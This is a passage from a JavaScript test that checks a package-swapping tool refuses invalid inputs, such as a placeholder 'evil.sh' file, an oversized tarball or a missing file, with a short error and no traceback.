    const odd = join(dir, "evil.sh"); writeFileSync(odd, "x");
    const big = join(dir, "nordvik-desktop-9.9.9.tar.gz"); writeFileSync(big, Buffer.alloc(1024 * 1024 + 1));
    for (const args of [["vulnerable", odd], ["vulnerable", big], ["other", pkg], ["vulnerable"], ["vulnerable", join(dir, "missing.tar.gz")]]) {
      const r = swap(args);
      assert.notEqual(r.status, 0, args.join(" "));
      assert.ok(!/Traceback/.test(r.stderr), `a short refusal, no traceback: ${r.stderr}`);
    }
    const manifestOnly = join(dir, "latest.json"); writeFileSync(manifestOnly, "{}");
    assert.notEqual(swap(["vulnerable", manifestOnly, "--manifest"]).status, 0, "--manifest needs a package");
    assert.equal(swap(["vulnerable", manifestOnly]).status, 0, "a hand-written latest.json is swapped as it is");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
